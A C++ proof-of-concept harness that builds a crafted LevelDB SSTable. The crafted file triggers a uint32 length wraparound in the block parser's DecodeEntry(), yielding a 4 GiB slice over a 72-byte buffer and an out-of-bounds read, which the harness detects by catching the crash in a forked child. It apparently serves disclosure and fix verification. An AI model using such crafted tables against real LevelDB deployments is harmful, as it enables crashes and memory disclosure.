// LevelWrap PoC harness -- drives the real LevelDB Table/Block parser on a
// crafted SSTable.  Vulnerable v1.23 DecodeEntry() sums non_shared +
// value_length in uint32_t; 1 + 0xffffffff wraps to 0, so the bounds check
// passes and Block::Iter returns a Slice of length 0xffffffff over a 72-byte
// heap block.  The fixed DecodeEntry() checks the lengths in two steps and
// marks the entry corrupt instead.
#include <sys/wait.h>
#include <unistd.h>

#include <cstdint>
#include <cstdio>
#include <fstream>
#include <string>

#include "leveldb/env.h"
#include "leveldb/iterator.h"
#include "leveldb/options.h"
#include "leveldb/table.h"
#include "table/block_builder.h"
#include "table/format.h"
#include "util/coding.h"
#include "util/crc32c.h"

using namespace leveldb;

// Append one uncompressed block plus LevelDB's 5-byte trailer (type + masked
// CRC32C over the block contents and type byte).  Returns the block offset.
static uint64_t WriteBlock(std::string* out, const std::string& contents) {
  uint64_t off = out->size();
  out->append(contents);
  char trailer[5];
  trailer[0] = 0;  // kNoCompression
  uint32_t crc = crc32c::Value(out->data() + off, contents.size() + 1);
  EncodeFixed32(trailer + 1, crc32c::Mask(crc));
  out->append(trailer, 5);
  return off;
}

static std::string BuildCraftedSSTable() {
  // Crafted data block.  Layout:
  //   [0]       shared      = 0
  //   [1]       non_shared  = 1
  //   [2..6]    value_length= UINT32_MAX (varint32 ff ff ff ff 0f)
  //   [7]       key byte 'a'
  //   [8..63]   zero padding
  //   [64..67]  restart[0]  = 0
  //   [68..71]  num_restarts= 1
  // Block constructor computes restarts_ = 72 - (1+1)*4 = 64, so the parser's
  // limit is data+64 while the entry begins at data+0 (p after varints = 7).
  std::string data;
  data.push_back('\x00');                  // shared = 0
  data.push_back('\x01');                  // non_shared = 1
  data.append("\xff\xff\xff\xff\x0f", 5);  // value_length = 0xffffffff
  data.push_back('a');                     // one key byte
  data.append(56, '\0');                   // pad to offset 64
  PutFixed32(&data, 0);                    // restart[0] = 0
  PutFixed32(&data, 1);                    // num_restarts = 1

  std::string out;
  uint64_t data_off = WriteBlock(&out, data);
  BlockHandle data_handle;
  data_handle.set_offset(data_off);
  data_handle.set_size(data.size());

  // Index block: one entry whose value is the BlockHandle of the data block.
  Options options;
  BlockBuilder index_builder(&options);
  std::string handle_encoded;
  data_handle.EncodeTo(&handle_encoded);
  index_builder.Add("z", handle_encoded);
  Slice index_contents = index_builder.Finish();
  uint64_t index_off = WriteBlock(&out, index_contents.ToString());
  BlockHandle index_handle;
  index_handle.set_offset(index_off);
  index_handle.set_size(index_contents.size());

  // SSTable footer: empty metaindex handle, index handle, magic.
  Footer footer;
  BlockHandle metaindex_handle;
  metaindex_handle.set_offset(0);
  metaindex_handle.set_size(0);
  footer.set_metaindex_handle(metaindex_handle);
  footer.set_index_handle(index_handle);
  std::string footer_encoding;
  footer.EncodeTo(&footer_encoding);
  out.append(footer_encoding);
  return out;
}

int main(int argc, char** argv) {
  if (argc < 2) {
    fprintf(stderr, "usage: %s <sst-path>\n", argv[0]);
    return 2;
  }
  const std::string path = argv[1];
  const std::string sst = BuildCraftedSSTable();
  {
    std::ofstream f(path, std::ios::binary | std::ios::trunc);
    f.write(sst.data(), static_cast<std::streamsize>(sst.size()));
  }

  Options options;
  RandomAccessFile* file = nullptr;
  Status s = Env::Default()->NewRandomAccessFile(path, &file);
  if (!s.ok()) {
    fprintf(stderr, "open failed: %s\n", s.ToString().c_str());
    return 2;
  }
  Table* table = nullptr;
  s = Table::Open(options, file, sst.size(), &table);
  if (!s.ok()) {
    printf("TABLE_OPEN_FAILED status=%s\n", s.ToString().c_str());
    delete file;
    return 2;
  }

  Iterator* it = table->NewIterator(ReadOptions());
  it->Seek("a");
  if (!it->Valid()) {
    printf("ITERATOR_INVALID status=%s\n", it->status().ToString().c_str());
    delete it;
    delete table;
    delete file;
    return 0;
  }

  Slice v = it->value();
  printf("ITERATOR_VALID key=%s value_size=%zu status=%s\n",
         it->key().ToString().c_str(), v.size(),
         it->status().ToString().c_str());

  // Touch the last byte of the forged 4 GiB slice in a child so we can report
  // the resulting SIGSEGV without terminating the harness.
  pid_t pid = fork();
  if (pid == 0) {
    volatile char c = v.data()[v.size() - 1];
    (void)c;
    _exit(0);
  }
  int st = 0;
  waitpid(pid, &st, 0);
  if (WIFSIGNALED(st)) {
    printf("OOB_READ_SIGNAL=%d\n", WTERMSIG(st));
  } else {
    printf("OOB_READ_EXIT=%d\n", WEXITSTATUS(st));
  }

  delete it;
  delete table;
  delete file;
  return 0;
}
